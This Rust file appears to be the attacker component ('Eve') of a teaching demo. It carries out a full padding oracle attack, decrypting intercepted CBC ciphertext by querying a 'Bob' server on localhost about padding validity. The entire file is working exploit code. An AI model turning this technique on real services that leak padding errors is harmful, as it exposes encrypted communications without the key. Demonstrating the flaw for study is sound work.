use clap::Parser;
use serde::{Deserialize, Serialize};
use std::time::Duration;
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::TcpStream;
use tokio::time::sleep;

#[derive(Debug, Clone, Serialize, Deserialize)]
struct PaddingValidationRequest {
    ciphertext: Vec<u8>,
    iv: Vec<u8>,
    session_id: String,
}

#[derive(Parser)]
#[command(name = "eve")]
#[command(about = "Eve - Network attacker exploiting padding oracle")]
struct Args {
    #[arg(short, long, default_value = "127.0.0.1:8080")]
    bob_address: String,
    
    #[arg(short, long, help = "Intercepted ciphertext (hex)")]
    ciphertext: String,
    
    #[arg(short, long, help = "Intercepted IV (hex)")]
    iv: String,
    
    #[arg(long, help = "Enable verbose attack output")]
    verbose: bool,
}

struct Eve {
    verbose: bool,
}

impl Eve {
    fn new(verbose: bool) -> Self {
        Eve { verbose }
    }

    async fn padding_oracle_query(&self, ciphertext: &[u8], iv: &[u8], bob_addr: &str) -> Result<bool, Box<dyn std::error::Error>> {
        let validation_req = PaddingValidationRequest {
            ciphertext: ciphertext.to_vec(),
            iv: iv.to_vec(),
            session_id: "eve_attack".to_string(),
        };

        let mut stream = TcpStream::connect(bob_addr).await?;
        let request_data = serde_json::to_vec(&validation_req)?;
        let request_len = request_data.len() as u32;

        // Send request
        stream.write_all(&request_len.to_be_bytes()).await?;
        stream.write_all(&request_data).await?;

        // Read response
        let mut response_len_bytes = [0u8; 4];
        stream.read_exact(&mut response_len_bytes).await?;
        let response_len = u32::from_be_bytes(response_len_bytes) as usize;

        let mut response_data = vec![0u8; response_len];
        stream.read_exact(&mut response_data).await?;

        let response = String::from_utf8(response_data)?;
        let is_valid = response.trim() == "VALID_PADDING";
        
        Ok(is_valid)
    }

    async fn attack_byte(&self, ciphertext: &[u8], iv: &[u8], block_index: usize, byte_index: usize, 
                        intermediate_block: &mut [u8], payload: &mut [u8], bob_addr: &str) -> Result<u8, Box<dyn std::error::Error>> {
        
        if self.verbose {
            let padding_value = (16 - byte_index) as u8;
            print!("   🎯 Attacking byte {} (padding {}): ", byte_index + 1, padding_value);
        }

        let mut queries = 0;
        for byte_guess in 0..=255u8 {
            payload[byte_index] = byte_guess;
            queries += 1;

            if self.padding_oracle_query(&payload[16..32], &payload[0..16], bob_addr).await? {
                // Validation logic from working attack.rs: corrupt previous byte if exists
                if byte_index > 0 {
                    let original = payload[byte_index - 1];
                    payload[byte_index - 1] = 0xff;
                    if !self.padding_oracle_query(&payload[16..32], &payload[0..16], bob_addr).await? {
                        payload[byte_index - 1] = original;
                        continue;
                    }
                    payload[byte_index - 1] = original;
                }

                // Use the exact formula from working attack.rs
                let intermediate_byte = (16 - byte_index) as u8 ^ byte_guess;
                intermediate_block[byte_index] = intermediate_byte;
                
                // Calculate actual plaintext byte using correct cipher_byte
                let cipher_byte = if block_index == 0 {
                    iv[byte_index]
                } else {
                    ciphertext[block_index * 16 + byte_index - 16]
                };
                
                let plaintext_byte = intermediate_byte ^ cipher_byte;
                
                if self.verbose {
                    let char_display = if plaintext_byte.is_ascii_graphic() || plaintext_byte == b' ' {
                        plaintext_byte as char
                    } else {
                        '.'
                    };
                    println!("'{}' (0x{:02x}) after {} queries", char_display, plaintext_byte, queries);
                }
                
                return Ok(plaintext_byte);
            }
            
            // Small delay to avoid overwhelming the server
            if queries % 50 == 0 {
                sleep(Duration::from_millis(10)).await;
            }
        }

        Err("Failed to find valid padding".into())
    }

    async fn perform_padding_oracle_attack(&self, ciphertext: &[u8], iv: &[u8], bob_addr: &str) -> Result<String, Box<dyn std::error::Error>> {
        println!("🕵️‍♀️ Eve starting padding oracle attack!");
        println!("   Target: {}", bob_addr);
        println!("   Ciphertext: {} bytes ({} blocks)", ciphertext.len(), ciphertext.len() / 16);
        println!();

        let num_blocks = ciphertext.len() / 16;
        let mut plaintext = Vec::new();
        let mut total_queries = 0;

        for block_idx in 0..num_blocks {
            println!("📦 Attacking block {} of {}", block_idx + 1, num_blocks);
            
            let mut intermediate_block = vec![0u8; 16];
            let mut block_plaintext = vec![0u8; 16];
            
            // Create payload: IV + target ciphertext block
            let mut payload = vec![0u8; 32];
            payload[..16].copy_from_slice(iv);
            payload[16..32].copy_from_slice(&ciphertext[block_idx * 16..(block_idx + 1) * 16]);
            
            // If not first block, use previous ciphertext block as IV
            if block_idx != 0 {
                payload = ciphertext[block_idx * 16 - 16..block_idx * 16 + 16].to_vec();
            }
            
            // Attack each byte from right to left
            for byte_idx in (0..16).rev() {
                match self.attack_byte(ciphertext, iv, block_idx, byte_idx, &mut intermediate_block, &mut payload, bob_addr).await {
                    Ok(plaintext_byte) => {
                        block_plaintext[byte_idx] = plaintext_byte;
                        total_queries += 256; // Approximate
                        
                        // Update payload for next byte - exact logic from attack.rs
                        for byte in byte_idx..16 {
                            let padding_byte = (16 - byte_idx + 1) as u8;
                            payload[byte] = padding_byte ^ intermediate_block[byte];
                        }
                    }
                    Err(e) => {
                        println!("   ❌ Failed to attack byte {}: {}", byte_idx + 1, e);
                        return Err(e);
                    }
                }
            }
            
            let block_string: String = block_plaintext.iter()
                .map(|&b| if b.is_ascii_graphic() || b == b' ' { b as char } else { '.' })
                .collect();
            
            println!("   Block {} decrypted: '{}'", block_idx + 1, block_string);
            println!();
            
            plaintext.extend_from_slice(&block_plaintext);
        }

        // Convert to string and clean up
        let decrypted_text: String = plaintext.iter()
            .map(|&b| if b.is_ascii_graphic() || b == b' ' || b == b'\n' { b as char } else { '.' })
            .collect();

        println!("🎉 ATTACK COMPLETED!");
        println!("   Total estimated queries: ~{}", total_queries);
        println!("   Decrypted message: '{}'", decrypted_text.trim());

        Ok(decrypted_text)
    }

    async fn run_attack(&self, ciphertext: &[u8], iv: &[u8], bob_addr: &str) -> Result<(), Box<dyn std::error::Error>> {
        println!("=== EVE'S PADDING ORACLE ATTACK ===");
        println!("🕵️‍♀️ Eve intercepted encrypted communication!");
        println!("🎯 Target server: {}", bob_addr);
        println!("📊 Intercepted data:");
        println!("   IV: {}", hex::encode(iv));
        println!("   Ciphertext: {}", hex::encode(ciphertext));
        println!();
        println!("🔓 Exploiting padding oracle vulnerability...");
        println!("   Strategy: Query server with modified ciphertext");
        println!("   Observe: Server reveals padding validation results");
        println!("   Result: Complete message decryption without key!");
        println!();

        self.perform_padding_oracle_attack(ciphertext, iv, bob_addr).await?;

        Ok(())
    }
}

#[tokio::main]
async fn main() -> Result<(), Box<dyn std::error::Error>> {
    let args = Args::parse();
    
    println!("🚀 Starting Eve's padding oracle attack tool...");
    
    let ciphertext = hex::decode(&args.ciphertext)
        .map_err(|_| "Invalid ciphertext hex format")?;
    let iv = hex::decode(&args.iv)
        .map_err(|_| "Invalid IV hex format")?;
    
    if iv.len() != 16 {
        return Err("IV must be exactly 16 bytes".into());
    }
    
    if ciphertext.len() % 16 != 0 {
        return Err("Ciphertext length must be multiple of 16 bytes".into());
    }
    
    let eve = Eve::new(args.verbose);
    eve.run_attack(&ciphertext, &iv, &args.bob_address).await?;
    
    Ok(())
}